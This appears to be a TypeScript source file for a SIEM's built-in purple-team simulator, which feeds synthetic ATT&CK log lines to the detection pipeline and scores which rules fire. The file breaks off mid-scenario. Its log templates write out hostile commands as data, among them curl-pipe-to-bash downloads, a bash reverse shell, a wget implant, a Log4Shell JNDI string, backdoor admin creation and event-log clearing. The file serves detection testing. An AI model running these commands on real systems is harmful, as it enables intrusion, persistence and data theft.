/**
 * ExSIEM Purple Team Engine
 *
 * Built-in attack simulator that injects realistic MITRE ATT&CK telemetry
 * into ExSIEM's own ingest pipeline, then scores how many detection rules fired.
 *
 * SOC teams run this weekly to validate detection coverage without needing a
 * separate red team engagement. Each scenario maps to a specific ATT&CK technique,
 * emits 5-10 representative log lines, and checks the alerts table for matches
 * within a 5-second window after injection.
 *
 * Coverage score:
 *   detected  → alert fired matching expected patterns           → 100 pts
 *   partial   → alert fired but lower-than-expected severity     → 50 pts
 *   missed    → no alert                                         → 0 pts
 *   overall   = Σ(pts) / (total_scenarios × 100) × 100
 *
 * #StumpIndustriesLLC;)
 */

import { randomUUID } from "crypto";
import { batchLogWriter } from "./batchLogWriter";
import type { BatchLogEntry } from "./batchLogWriter";
import { parseLogLine } from "./logParsers";
import { normalizeParsedLine } from "./logNormalizer";
import { db } from "./db";
import { alerts, correlationRules, purpleTeamRuns } from "@shared/schema";
import { createChildLogger } from "./logger";
import { eq, gte, lte, and, count, sql, desc } from "drizzle-orm";

const log = createChildLogger("purple-team");

// ── Public interfaces ──────────────────────────────────────────────────────────

export interface PurpleTeamScenario {
  id: string;
  name: string;
  description: string;
  mitreId: string;        // e.g. "T1110.001"
  tacticId: string;       // e.g. "TA0006"
  tacticName: string;
  category: string;       // "authentication"|"malware"|"network"|etc.
  difficulty: "low" | "medium" | "high" | "critical";
  // Representative VENDOR log lines, injected through the real parser. Most
  // scenarios carry 5-10. A scenario whose detection is a VOLUME rule carries at
  // least that rule's threshold of events on ONE entity — see impact-001, whose
  // "thousands of files renamed" used to be two renames, which no volume rule
  // could count and which made the simulator's missing host key unobservable.
  logTemplates: string[];
  expectedRulePatterns: string[]; // substrings that SHOULD appear in rule/alert title or description
  iocValues: string[];    // IPs / domains / hashes to seed as IOCs
}

export interface SimulationRun {
  id: string;
  tenantId: string;
  scenarioIds: string[];
  status: "running" | "complete" | "failed";
  startedAt: Date;
  completedAt?: Date;
  results: ScenarioResult[];
  overallCoverageScore: number; // 0-100
  totalScenariosRun: number;
  logsInjected: number;
  detectedCount: number;
  missedCount: number;
  partialCount: number;
  // Set when status === "failed": a safe (non-stack) description of what broke,
  // including the synthetic "owning worker lost" reconciliation (see rowToRun).
  error?: string;
}

export interface ScenarioResult {
  scenarioId: string;
  scenarioName: string;
  mitreId: string;
  detected: boolean;
  partial: boolean;
  alertsFired: number;
  logsInjected: number;
  matchedRuleIds: string[];
  missedPatterns: string[];
  coverageScore: number; // 0-100 for this scenario
  recommendation: string;
}

// ── Scenario library ───────────────────────────────────────────────────────────

const SCENARIOS: PurpleTeamScenario[] = [

  // ── Credential Access ──────────────────────────────────────────────────────

  {
    id: "cred-001",
    name: "SSH Brute Force",
    description: "Attacker attempts hundreds of SSH password guesses against a Linux host.",
    mitreId: "T1110.001",
    tacticId: "TA0006",
    tacticName: "Credential Access",
    category: "authentication",
    difficulty: "low",
    logTemplates: [
      "May 13 03:14:22 web01 sshd[4421]: Failed password for root from 198.51.100.77 port 43210 ssh2",
      "May 13 03:14:23 web01 sshd[4422]: Failed password for admin from 198.51.100.77 port 43211 ssh2",
      "May 13 03:14:24 web01 sshd[4423]: Failed password for ubuntu from 198.51.100.77 port 43212 ssh2",
      "May 13 03:14:25 web01 sshd[4424]: Failed password for root from 198.51.100.77 port 43213 ssh2",
      "May 13 03:14:26 web01 sshd[4425]: Failed password for deploy from 198.51.100.77 port 43214 ssh2",
      "May 13 03:14:27 web01 sshd[4426]: Failed password for oracle from 198.51.100.77 port 43215 ssh2",
      "May 13 03:14:28 web01 sshd[4427]: Failed password for postgres from 198.51.100.77 port 43216 ssh2",
    ],
    expectedRulePatterns: ["brute force", "ssh", "failed password", "multiple failed"],
    iocValues: ["198.51.100.77"],
  },

  {
    id: "cred-002",
    name: "Password Spray — Office 365",
    description: "Low-and-slow password spray across many O365 accounts using a single common password.",
    mitreId: "T1110.003",
    tacticId: "TA0006",
    tacticName: "Credential Access",
    category: "authentication",
    difficulty: "medium",
    logTemplates: [
      `{"time":"2026-05-13T03:20:00Z","Operation":"UserLoginFailed","UserId":"alice@corp.example","ClientIP":"203.0.113.44","LogonError":"InvalidPassword","UserAgent":"python-requests/2.31"}`,
      `{"time":"2026-05-13T03:20:30Z","Operation":"UserLoginFailed","UserId":"bob@corp.example","ClientIP":"203.0.113.44","LogonError":"InvalidPassword","UserAgent":"python-requests/2.31"}`,
      `{"time":"2026-05-13T03:21:00Z","Operation":"UserLoginFailed","UserId":"carol@corp.example","ClientIP":"203.0.113.44","LogonError":"InvalidPassword","UserAgent":"python-requests/2.31"}`,
      `{"time":"2026-05-13T03:21:30Z","Operation":"UserLoginFailed","UserId":"dave@corp.example","ClientIP":"203.0.113.44","LogonError":"InvalidPassword","UserAgent":"python-requests/2.31"}`,
      `{"time":"2026-05-13T03:22:00Z","Operation":"UserLoginFailed","UserId":"eve@corp.example","ClientIP":"203.0.113.44","LogonError":"InvalidPassword","UserAgent":"python-requests/2.31"}`,
    ],
    expectedRulePatterns: ["password spray", "o365", "multiple accounts", "office 365"],
    iocValues: ["203.0.113.44"],
  },

  {
    id: "cred-003",
    name: "LSASS Credential Dumping",
    description: "Mimikatz-style LSASS memory dump to extract plaintext credentials on Windows.",
    mitreId: "T1003.001",
    tacticId: "TA0006",
    tacticName: "Credential Access",
    category: "malware",
    difficulty: "high",
    logTemplates: [
      `{"EventID":4656,"TimeCreated":"2026-05-13T04:00:01Z","Computer":"WIN-DC01","SubjectUserName":"SYSTEM","ObjectName":"\\\\Device\\\\HarddiskVolume2\\\\Windows\\\\System32\\\\lsass.exe","AccessMask":"0x1FFFFF","ProcessName":"C:\\\\Tools\\\\mimikatz.exe"}`,
      `{"EventID":10,"TimeCreated":"2026-05-13T04:00:02Z","Computer":"WIN-DC01","SourceImage":"C:\\\\Tools\\\\mimikatz.exe","TargetImage":"C:\\\\Windows\\\\system32\\\\lsass.exe","CallTrace":"C:\\\\Windows\\\\SYSTEM32\\\\ntdll.dll+0x9e0a4"}`,
      `{"EventID":4663,"TimeCreated":"2026-05-13T04:00:03Z","Computer":"WIN-DC01","SubjectUserName":"attacker","ObjectName":"lsass.exe","AccessMask":"0x10","ProcessName":"C:\\\\Tools\\\\mimikatz.exe"}`,
      `{"EventID":4624,"TimeCreated":"2026-05-13T04:00:10Z","Computer":"WIN-DC01","SubjectUserName":"administrator","LogonType":3,"IpAddress":"10.10.5.22","LogonProcessName":"NtLmSsp"}`,
      `{"EventID":4648,"TimeCreated":"2026-05-13T04:00:11Z","Computer":"WIN-DC01","SubjectUserName":"attacker","TargetUserName":"administrator","IpAddress":"10.10.5.22"}`,
    ],
    expectedRulePatterns: ["lsass", "credential dump", "mimikatz", "process access"],
    iocValues: ["10.10.5.22"],
  },

  {
    id: "cred-004",
    name: "Kerberoasting",
    description: "Attacker requests Kerberos service tickets for SPNs and cracks them offline.",
    mitreId: "T1558.003",
    tacticId: "TA0006",
    tacticName: "Credential Access",
    category: "authentication",
    difficulty: "medium",
    logTemplates: [
      `{"EventID":4769,"TimeCreated":"2026-05-13T05:10:00Z","Computer":"WIN-DC01","AccountName":"low_priv_user","ServiceName":"MSSQLSvc/sql01.corp.local:1433","TicketOptions":"0x40810000","TicketEncryptionType":"0x17","IpAddress":"10.10.3.88"}`,
      `{"EventID":4769,"TimeCreated":"2026-05-13T05:10:01Z","Computer":"WIN-DC01","AccountName":"low_priv_user","ServiceName":"HTTP/sharepoint.corp.local","TicketOptions":"0x40810000","TicketEncryptionType":"0x17","IpAddress":"10.10.3.88"}`,
      `{"EventID":4769,"TimeCreated":"2026-05-13T05:10:02Z","Computer":"WIN-DC01","AccountName":"low_priv_user","ServiceName":"CIFS/fileserver01.corp.local","TicketOptions":"0x40810000","TicketEncryptionType":"0x17","IpAddress":"10.10.3.88"}`,
      `{"EventID":4769,"TimeCreated":"2026-05-13T05:10:03Z","Computer":"WIN-DC01","AccountName":"low_priv_user","ServiceName":"MSSQLSvc/sql02.corp.local:1433","TicketOptions":"0x40810000","TicketEncryptionType":"0x17","IpAddress":"10.10.3.88"}`,
      `{"EventID":4769,"TimeCreated":"2026-05-13T05:10:04Z","Computer":"WIN-DC01","AccountName":"low_priv_user","ServiceName":"TERMSRV/rdphost.corp.local","TicketOptions":"0x40810000","TicketEncryptionType":"0x17","IpAddress":"10.10.3.88"}`,
    ],
    expectedRulePatterns: ["kerberoasting", "kerberos", "service ticket", "rc4", "ticket request"],
    iocValues: ["10.10.3.88"],
  },

  // ── Initial Access ─────────────────────────────────────────────────────────

  {
    id: "init-001",
    name: "Phishing — Malicious Attachment Opened",
    description: "User opens a macro-enabled Word document delivered via spearphishing email.",
    mitreId: "T1566.001",
    tacticId: "TA0001",
    tacticName: "Initial Access",
    category: "phishing",
    difficulty: "low",
    logTemplates: [
      `{"EventID":4688,"TimeCreated":"2026-05-13T09:00:01Z","Computer":"DESKTOP-ALICE","NewProcessName":"C:\\\\Windows\\\\System32\\\\wscript.exe","ParentProcessName":"C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE","CommandLine":"wscript.exe /b /nologo C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Temp\\\\payload.vbs"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T09:00:02Z","Computer":"DESKTOP-ALICE","NewProcessName":"C:\\\\Windows\\\\System32\\\\cmd.exe","ParentProcessName":"wscript.exe","CommandLine":"cmd.exe /c powershell -enc JABjAGwAaQBlAG4AdAA="}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T09:00:03Z","Computer":"DESKTOP-ALICE","NewProcessName":"C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe","ParentProcessName":"cmd.exe","CommandLine":"powershell -enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0"}`,
      `May 13 09:00:05 mailgw postfix/smtp[8801]: 3D5F14A: to=<alice@corp.example>, relay=corp-mx.example.com[10.0.1.25]:25, status=sent (250 ok: Message 98765432 accepted)`,
      `{"time":"2026-05-13T09:00:06Z","src":"10.10.1.45","dst":"192.0.2.104","proto":"tcp","dport":443,"bytes_out":2048,"bytes_in":512000,"action":"allow","app":"ssl"}`,
    ],
    expectedRulePatterns: ["phishing", "macro", "office", "suspicious child process", "wscript"],
    iocValues: ["192.0.2.104"],
  },

  {
    id: "init-002",
    name: "Exploit Public-Facing Application (Log4Shell)",
    description: "Attacker exploits CVE-2021-44228 Log4Shell in an internet-facing Java application.",
    mitreId: "T1190",
    tacticId: "TA0001",
    tacticName: "Initial Access",
    category: "network",
    difficulty: "critical",
    logTemplates: [
      "2026-05-13 10:05:00,123 ERROR [http-nio-8080-exec-1] - Error resolving: ${jndi:ldap://198.51.100.22:1389/a}",
      '10.0.0.1 - - [13/May/2026:10:05:00 +0000] "GET /api/user HTTP/1.1" 200 1234 "-" "${jndi:ldap://198.51.100.22:1389/Exploit}"',
      `{"time":"2026-05-13T10:05:01Z","src":"10.0.0.5","dst":"198.51.100.22","proto":"tcp","dport":1389,"action":"allow","bytes_out":80}`,
      `{"EventID":1,"TimeCreated":"2026-05-13T10:05:02Z","Computer":"appserver01","Image":"C:\\\\java\\\\bin\\\\java.exe","CommandLine":"java -jar /opt/app/server.jar","ChildImage":"/bin/sh","ChildCommandLine":"sh -c curl http://198.51.100.22/shell.sh | bash"}`,
      `{"time":"2026-05-13T10:05:03Z","src":"10.0.0.5","dst":"198.51.100.22","proto":"tcp","dport":80,"action":"allow","bytes_out":64,"bytes_in":4096}`,
    ],
    expectedRulePatterns: ["log4shell", "jndi", "log4j", "exploit", "rce"],
    iocValues: ["198.51.100.22"],
  },

  {
    id: "init-003",
    name: "Supply Chain Compromise — Trojanized Package",
    description: "Malicious npm package executes a reverse shell during install (dependency confusion attack).",
    mitreId: "T1195.002",
    tacticId: "TA0001",
    tacticName: "Initial Access",
    category: "malware",
    difficulty: "high",
    logTemplates: [
      `{"time":"2026-05-13T11:00:00Z","host":"build-server-01","process":"npm","message":"installing corp-internal-utils@3.1.0 from registry https://registry.npmjs.org"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T11:00:05Z","Computer":"build-server-01","NewProcessName":"/bin/sh","ParentProcessName":"/usr/bin/node","CommandLine":"sh -c bash -i >& /dev/tcp/203.0.113.99/4444 0>&1"}`,
      `{"time":"2026-05-13T11:00:06Z","src":"10.20.1.5","dst":"203.0.113.99","proto":"tcp","dport":4444,"action":"allow","bytes_out":256,"bytes_in":1024}`,
      `{"time":"2026-05-13T11:00:07Z","host":"build-server-01","process":"bash","user":"build","message":"whoami; id; cat /etc/passwd"}`,
      `{"time":"2026-05-13T11:00:08Z","host":"build-server-01","process":"bash","user":"build","message":"curl -s http://203.0.113.99/dropper.sh | bash"}`,
    ],
    expectedRulePatterns: ["supply chain", "reverse shell", "outbound shell", "suspicious npm"],
    iocValues: ["203.0.113.99"],
  },

  // ── Persistence ────────────────────────────────────────────────────────────

  {
    id: "pers-001",
    name: "Scheduled Task Persistence",
    description: "Attacker creates a scheduled task to maintain persistence on Windows host.",
    mitreId: "T1053.005",
    tacticId: "TA0003",
    tacticName: "Persistence",
    category: "malware",
    difficulty: "low",
    logTemplates: [
      `{"EventID":4698,"TimeCreated":"2026-05-13T12:00:00Z","Computer":"WIN-WS01","SubjectUserName":"attacker","TaskName":"\\\\Microsoft\\\\Windows\\\\SystemUpdate","TaskContent":"<Exec><Command>C:\\\\ProgramData\\\\svchost32.exe</Command></Exec>"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T12:00:01Z","Computer":"WIN-WS01","NewProcessName":"C:\\\\Windows\\\\System32\\\\schtasks.exe","CommandLine":"schtasks /create /tn SystemUpdate /tr C:\\\\ProgramData\\\\svchost32.exe /sc onlogon /ru SYSTEM /f"}`,
      `{"EventID":7045,"TimeCreated":"2026-05-13T12:00:02Z","Computer":"WIN-WS01","ServiceName":"SystemUpdate","ImagePath":"C:\\\\ProgramData\\\\svchost32.exe","StartType":"auto start","AccountName":"LocalSystem"}`,
      `{"EventID":4625,"TimeCreated":"2026-05-13T12:00:05Z","Computer":"WIN-WS01","SubjectUserName":"SYSTEM","ProcessName":"C:\\\\ProgramData\\\\svchost32.exe"}`,
      `{"time":"2026-05-13T12:00:10Z","src":"10.10.1.45","dst":"192.0.2.221","proto":"tcp","dport":443,"bytes_out":512,"action":"allow"}`,
    ],
    expectedRulePatterns: ["scheduled task", "persistence", "schtasks", "new service"],
    iocValues: ["192.0.2.221"],
  },

  {
    id: "pers-002",
    name: "Registry Run Key Persistence",
    description: "Malware writes a run key in HKCU to survive reboots.",
    mitreId: "T1547.001",
    tacticId: "TA0003",
    tacticName: "Persistence",
    category: "malware",
    difficulty: "low",
    logTemplates: [
      `{"EventID":13,"TimeCreated":"2026-05-13T12:30:00Z","Computer":"WIN-WS02","EventType":"SetValue","Image":"C:\\\\Users\\\\bob\\\\AppData\\\\Roaming\\\\Chrome\\\\chromeupdate.exe","TargetObject":"HKU\\\\S-1-5-21-111\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\ChromeUpdater","Details":"C:\\\\Users\\\\bob\\\\AppData\\\\Roaming\\\\Chrome\\\\chromeupdate.exe"}`,
      `{"EventID":4657,"TimeCreated":"2026-05-13T12:30:01Z","Computer":"WIN-WS02","SubjectUserName":"bob","ObjectName":"\\\\REGISTRY\\\\USER\\\\S-1-5-21-111\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run","ObjectValueName":"ChromeUpdater","NewValue":"C:\\\\Users\\\\bob\\\\AppData\\\\Roaming\\\\Chrome\\\\chromeupdate.exe"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T12:30:02Z","Computer":"WIN-WS02","NewProcessName":"C:\\\\Users\\\\bob\\\\AppData\\\\Roaming\\\\Chrome\\\\chromeupdate.exe","ParentProcessName":"C:\\\\Windows\\\\System32\\\\userinit.exe"}`,
      `{"time":"2026-05-13T12:30:05Z","src":"10.10.1.46","dst":"192.0.2.91","proto":"tcp","dport":4443,"action":"allow","bytes_out":1024}`,
      `{"EventID":4689,"TimeCreated":"2026-05-13T12:31:00Z","Computer":"WIN-WS02","ProcessName":"C:\\\\Users\\\\bob\\\\AppData\\\\Roaming\\\\Chrome\\\\chromeupdate.exe","ExitStatus":"0x0"}`,
    ],
    expectedRulePatterns: ["registry run key", "persistence", "run key", "autoruns"],
    iocValues: ["192.0.2.91"],
  },

  {
    id: "pers-003",
    name: "Web Shell Upload",
    description: "Attacker uploads a PHP web shell to a compromised web server.",
    mitreId: "T1505.003",
    tacticId: "TA0003",
    tacticName: "Persistence",
    category: "network",
    difficulty: "medium",
    logTemplates: [
      `10.0.0.1 - - [13/May/2026:13:00:00 +0000] "POST /wp-content/uploads/2026/05/img_thumb.php HTTP/1.1" 200 312 "-" "Mozilla/5.0"`,
      `10.0.0.1 - - [13/May/2026:13:00:01 +0000] "GET /wp-content/uploads/2026/05/img_thumb.php?cmd=id HTTP/1.1" 200 28 "-" "curl/7.88"`,
      `10.0.0.1 - - [13/May/2026:13:00:02 +0000] "GET /wp-content/uploads/2026/05/img_thumb.php?cmd=cat+/etc/passwd HTTP/1.1" 200 1821 "-" "curl/7.88"`,
      `{"time":"2026-05-13T13:00:05Z","host":"web01","process":"apache2","message":"child process /usr/bin/php executed: /bin/sh -c 'wget http://203.0.113.15/implant -O /tmp/.x && chmod +x /tmp/.x && /tmp/.x'"}`,
      `{"time":"2026-05-13T13:00:10Z","src":"10.0.0.5","dst":"203.0.113.15","proto":"tcp","dport":80,"action":"allow","bytes_out":64,"bytes_in":51200}`,
    ],
    expectedRulePatterns: ["web shell", "php shell", "suspicious upload", "cmd parameter"],
    iocValues: ["203.0.113.15"],
  },

  {
    id: "pers-004",
    name: "New Local Administrator Account",
    description: "Attacker creates a hidden backdoor administrator account for re-entry.",
    mitreId: "T1136.001",
    tacticId: "TA0003",
    tacticName: "Persistence",
    category: "authentication",
    difficulty: "low",
    logTemplates: [
      `{"EventID":4720,"TimeCreated":"2026-05-13T14:00:00Z","Computer":"WIN-WS03","SubjectUserName":"attacker","TargetUserName":"support$","DisplayName":"Windows Support","SamAccountName":"support$"}`,
      `{"EventID":4732,"TimeCreated":"2026-05-13T14:00:01Z","Computer":"WIN-WS03","SubjectUserName":"attacker","MemberName":"support$","GroupName":"Administrators"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T14:00:00Z","Computer":"WIN-WS03","NewProcessName":"C:\\\\Windows\\\\System32\\\\net.exe","CommandLine":"net user support$ P@ssw0rd123! /add /active:yes"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T14:00:01Z","Computer":"WIN-WS03","NewProcessName":"C:\\\\Windows\\\\System32\\\\net.exe","CommandLine":"net localgroup Administrators support$ /add"}`,
      `{"EventID":4624,"TimeCreated":"2026-05-13T14:05:00Z","Computer":"WIN-WS03","SubjectUserName":"support$","LogonType":3,"IpAddress":"10.10.5.22"}`,
    ],
    expectedRulePatterns: ["new local admin", "account created", "administrator group", "backdoor account"],
    iocValues: ["10.10.5.22"],
  },

  // ── Privilege Escalation ──────────────────────────────────────────────────

  {
    id: "priv-001",
    name: "Sudo Abuse (sudoers misconfiguration)",
    description: "Attacker exploits an overly permissive sudoers entry to gain root.",
    mitreId: "T1548.003",
    tacticId: "TA0004",
    tacticName: "Privilege Escalation",
    category: "authentication",
    difficulty: "medium",
    logTemplates: [
      `May 13 15:00:00 linux01 sudo: attacker : TTY=pts/1 ; PWD=/home/attacker ; USER=root ; COMMAND=/usr/bin/vim /etc/sudoers`,
      `May 13 15:00:01 linux01 sudo: attacker : TTY=pts/1 ; PWD=/home/attacker ; USER=root ; COMMAND=/bin/bash`,
      `May 13 15:00:02 linux01 su: pam_unix(su:session): session opened for user root by attacker(uid=1001)`,
      `May 13 15:00:03 linux01 sshd[9001]: Accepted publickey for root from 10.10.5.22 port 55100 ssh2`,
      `May 13 15:00:05 linux01 useradd[9100]: new user: name=backdoor2, UID=0, GID=0, home=/root, shell=/bin/bash`,
    ],
    expectedRulePatterns: ["sudo", "privilege escalation", "root shell", "uid=0"],
    iocValues: ["10.10.5.22"],
  },

  {
    id: "priv-002",
    name: "SUID Binary Abuse",
    description: "Attacker abuses a misconfigured SUID binary to obtain a root shell.",
    mitreId: "T1548.001",
    tacticId: "TA0004",
    tacticName: "Privilege Escalation",
    category: "authentication",
    difficulty: "medium",
    logTemplates: [
      `May 13 15:30:00 linux02 kernel: [1234567.890] audit: type=SYSCALL msg=audit(1715612200.001:4501): arch=c000003e syscall=59 success=yes exe="/usr/bin/find" ppid=1234 pid=5678 uid=1001 gid=1001 euid=0 egid=0`,
      `May 13 15:30:01 linux02 kernel: [1234567.900] audit: type=EXECVE msg=audit(1715612200.002:4502): argc=4 a0="find" a1="." a2="-exec" a3="/bin/sh -p"`,
      `May 13 15:30:02 linux02 bash: root: bash started with euid=0 for user attacker(uid=1001)`,
      `May 13 15:30:03 linux02 sudo:attacker : TTY=pts/2 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/id`,
      `May 13 15:30:05 linux02 useradd[9200]: new user: name=backdoor3, UID=0, GID=0, home=/root, shell=/bin/bash`,
    ],
    expectedRulePatterns: ["suid", "privilege escalation", "setuid", "euid=0"],
    iocValues: [],
  },

  {
    id: "priv-003",
    name: "Token Impersonation (Windows)",
    description: "Attacker uses token impersonation to escalate from service account to SYSTEM.",
    mitreId: "T1134.001",
    tacticId: "TA0004",
    tacticName: "Privilege Escalation",
    category: "malware",
    difficulty: "high",
    logTemplates: [
      `{"EventID":4672,"TimeCreated":"2026-05-13T16:00:00Z","Computer":"WIN-SRV02","SubjectUserName":"svc-web","PrivilegeList":"SeImpersonatePrivilege\\nSeAssignPrimaryTokenPrivilege"}`,
      `{"EventID":4624,"TimeCreated":"2026-05-13T16:00:01Z","Computer":"WIN-SRV02","SubjectUserName":"SYSTEM","LogonType":5,"ImpersonationLevel":"Impersonation","ProcessName":"C:\\\\Windows\\\\System32\\\\services.exe"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T16:00:02Z","Computer":"WIN-SRV02","NewProcessName":"C:\\\\Windows\\\\System32\\\\cmd.exe","SubjectUserName":"SYSTEM","ParentProcessName":"C:\\\\Tools\\\\JuicyPotato.exe"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T16:00:03Z","Computer":"WIN-SRV02","NewProcessName":"C:\\\\Windows\\\\System32\\\\net.exe","CommandLine":"net user backdoor Backdoor1! /add","SubjectUserName":"SYSTEM"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T16:00:04Z","Computer":"WIN-SRV02","NewProcessName":"C:\\\\Windows\\\\System32\\\\net.exe","CommandLine":"net localgroup Administrators backdoor /add","SubjectUserName":"SYSTEM"}`,
    ],
    expectedRulePatterns: ["token impersonation", "juicypotato", "seimpersonateprivilege", "privilege abuse"],
    iocValues: [],
  },

  {
    id: "priv-004",
    name: "UAC Bypass via fodhelper",
    description: "Attacker uses the fodhelper.exe UAC bypass to spawn elevated process.",
    mitreId: "T1548.002",
    tacticId: "TA0004",
    tacticName: "Privilege Escalation",
    category: "malware",
    difficulty: "medium",
    logTemplates: [
      `{"EventID":13,"TimeCreated":"2026-05-13T16:30:00Z","Computer":"WIN-WS04","Image":"C:\\\\Windows\\\\System32\\\\reg.exe","TargetObject":"HKCU\\\\Software\\\\Classes\\\\ms-settings\\\\shell\\\\open\\\\command","Details":"C:\\\\Windows\\\\System32\\\\cmd.exe /k net user"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T16:30:01Z","Computer":"WIN-WS04","NewProcessName":"C:\\\\Windows\\\\System32\\\\fodhelper.exe","ParentProcessName":"C:\\\\Windows\\\\System32\\\\cmd.exe","IntegrityLevel":"Medium"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T16:30:02Z","Computer":"WIN-WS04","NewProcessName":"C:\\\\Windows\\\\System32\\\\cmd.exe","ParentProcessName":"C:\\\\Windows\\\\System32\\\\fodhelper.exe","IntegrityLevel":"High"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T16:30:03Z","Computer":"WIN-WS04","NewProcessName":"C:\\\\Windows\\\\System32\\\\net.exe","CommandLine":"net localgroup Administrators attacker /add","IntegrityLevel":"High"}`,
      `{"EventID":4732,"TimeCreated":"2026-05-13T16:30:04Z","Computer":"WIN-WS04","SubjectUserName":"attacker","MemberName":"attacker","GroupName":"Administrators"}`,
    ],
    expectedRulePatterns: ["uac bypass", "fodhelper", "uac", "elevated process"],
    iocValues: [],
  },

  // ── Defense Evasion ────────────────────────────────────────────────────────

  {
    id: "evade-001",
    name: "Windows Event Log Clearing",
    description: "Attacker clears Security, System, and Application event logs to cover tracks.",
    mitreId: "T1070.001",
    tacticId: "TA0005",
    tacticName: "Defense Evasion",
    category: "malware",
    difficulty: "low",
    logTemplates: [
      `{"EventID":1102,"TimeCreated":"2026-05-13T17:00:00Z","Computer":"WIN-WS05","SubjectUserName":"attacker","SubjectDomainName":"CORP","Channel":"Security"}`,
      `{"EventID":104,"TimeCreated":"2026-05-13T17:00:01Z","Computer":"WIN-WS05","Channel":"System","UserName":"CORP\\\\attacker"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T17:00:00Z","Computer":"WIN-WS05","NewProcessName":"C:\\\\Windows\\\\System32\\\\wevtutil.exe","CommandLine":"wevtutil cl Security"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T17:00:01Z","Computer":"WIN-WS05","NewProcessName":"C:\\\\Windows\\\\System32\\\\wevtutil.exe","CommandLine":"wevtutil cl System"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T17:00:02Z","Computer":"WIN-WS05","NewProcessName":"C:\\\\Windows\\\\System32\\\\wevtutil.exe","CommandLine":"wevtutil cl Application"}`,
    ],
    expectedRulePatterns: ["log clearing", "event log cleared", "wevtutil", "audit log deleted"],
    iocValues: [],
  },

  {
    id: "evade-002",
    name: "Timestomping",
    description: "Attacker modifies file timestamps using PowerShell to blend malicious files with legitimate ones.",
    mitreId: "T1070.006",
    tacticId: "TA0005",
    tacticName: "Defense Evasion",
    category: "malware",
    difficulty: "medium",
    logTemplates: [
      `{"EventID":4688,"TimeCreated":"2026-05-13T17:30:00Z","Computer":"WIN-WS06","NewProcessName":"C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe","CommandLine":"powershell -c \"(Get-Item C:\\\\ProgramData\\\\svchost32.exe).CreationTime = '01/01/2020 00:00:00'\""}`,
      `{"EventID":4663,"TimeCreated":"2026-05-13T17:30:01Z","Computer":"WIN-WS06","ObjectName":"C:\\\\ProgramData\\\\svchost32.exe","AccessMask":"0x40","ProcessName":"powershell.exe"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T17:30:02Z","Computer":"WIN-WS06","NewProcessName":"C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe","CommandLine":"powershell -c \"(Get-Item C:\\\\ProgramData\\\\svchost32.exe).LastWriteTime = '01/01/2020 00:00:00'\""}`,
      `{"EventID":11,"TimeCreated":"2026-05-13T17:30:03Z","Computer":"WIN-WS06","TargetFilename":"C:\\\\ProgramData\\\\svchost32.exe","CreationUtcTime":"2020-01-01 00:00:00.000"}`,
      `{"EventID":4663,"TimeCreated":"2026-05-13T17:30:04Z","Computer":"WIN-WS06","ObjectName":"C:\\\\ProgramData\\\\svchost32.exe","AccessMask":"0x80","ProcessName":"powershell.exe"}`,
    ],
    expectedRulePatterns: ["timestomping", "timestamp modification", "file time change"],
    iocValues: [],
  },

  {
    id: "evade-003",
    name: "Process Injection (CreateRemoteThread)",
    description: "Attacker injects shellcode into a legitimate process (explorer.exe) via CreateRemoteThread.",
    mitreId: "T1055.001",
    tacticId: "TA0005",
    tacticName: "Defense Evasion",
    category: "malware",
    difficulty: "high",
    logTemplates: [
      `{"EventID":8,"TimeCreated":"2026-05-13T18:00:00Z","Computer":"WIN-WS07","SourceImage":"C:\\\\Tools\\\\injector.exe","TargetImage":"C:\\\\Windows\\\\explorer.exe","StartAddress":"0x7FF8A1234000","StartModule":null}`,
      `{"EventID":10,"TimeCreated":"2026-05-13T18:00:01Z","Computer":"WIN-WS07","SourceImage":"C:\\\\Tools\\\\injector.exe","TargetImage":"C:\\\\Windows\\\\explorer.exe","GrantedAccess":"0x1F0FFF"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T18:00:02Z","Computer":"WIN-WS07","NewProcessName":"C:\\\\Windows\\\\System32\\\\rundll32.exe","ParentProcessName":"C:\\\\Windows\\\\explorer.exe","CommandLine":"rundll32.exe --payload"}`,
      `{"time":"2026-05-13T18:00:03Z","src":"10.10.1.47","dst":"192.0.2.220","proto":"tcp","dport":443,"bytes_out":51200,"action":"allow"}`,
      `{"EventID":3,"TimeCreated":"2026-05-13T18:00:04Z","Computer":"WIN-WS07","Image":"C:\\\\Windows\\\\explorer.exe","DestinationIp":"192.0.2.220","DestinationPort":443}`,
    ],
    expectedRulePatterns: ["process injection", "createremotethread", "code injection", "hollowing"],
    iocValues: ["192.0.2.220"],
  },

  {
    id: "evade-004",
    name: "PowerShell Base64 Obfuscation",
    description: "Attacker uses base64-encoded PowerShell to evade simple pattern matching.",
    mitreId: "T1027",
    tacticId: "TA0005",
    tacticName: "Defense Evasion",
    category: "malware",
    difficulty: "low",
    logTemplates: [
